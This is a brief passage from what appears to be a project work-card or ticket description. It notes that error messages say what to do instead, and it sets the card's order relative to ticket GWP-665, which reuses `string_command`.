  intended, each message says what to do instead.
- **Order with GWP-665** (same group): no code dependency; this card lands first and GWP-665 reuses `string_command`.
